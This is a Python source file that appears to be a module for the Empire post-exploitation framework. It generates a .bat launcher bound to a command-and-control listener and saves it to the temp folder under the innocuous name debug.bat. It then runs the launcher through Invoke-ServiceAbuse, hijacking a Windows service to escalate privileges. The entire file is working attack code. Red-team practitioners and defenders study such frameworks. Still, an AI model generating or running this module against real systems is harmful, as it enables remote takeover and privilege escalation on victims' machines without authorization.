from empire.server.core.exceptions import ModuleValidationException
from empire.server.core.module_context import ModuleContext
from empire.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # extract all of our options
        service_name = params["ServiceName"]

        # generate the .bat launcher code to write out to the specified location
        launcher = context.main_menu.stagertemplatesv2.new_instance(
            "windows_launcher_bat"
        )
        launcher.options["Listener"]["Value"] = params["Listener"]
        launcher.options["Delete"]["Value"] = True
        launcher_code = launcher.generate()

        # PowerShell code to write the launcher.bat out
        script_end = ';$tempLoc = "$env:temp\\debug.bat"'
        script_end += '\n$batCode = @"\n' + launcher_code + '"@\n'
        script_end += "$batCode | Out-File -Encoding ASCII $tempLoc ;\n"
        script_end += '"Launcher bat written to $tempLoc `n";\n'

        if launcher_code == "":
            raise ModuleValidationException("Error in launcher .bat generation.")

        script_end += (
            'Invoke-ServiceAbuse -ServiceName "'
            + service_name
            + '" -Command "C:\\Windows\\System32\\cmd.exe /C `"$env:Temp\\debug.bat`""'
        )

        return context.finish(script_end)
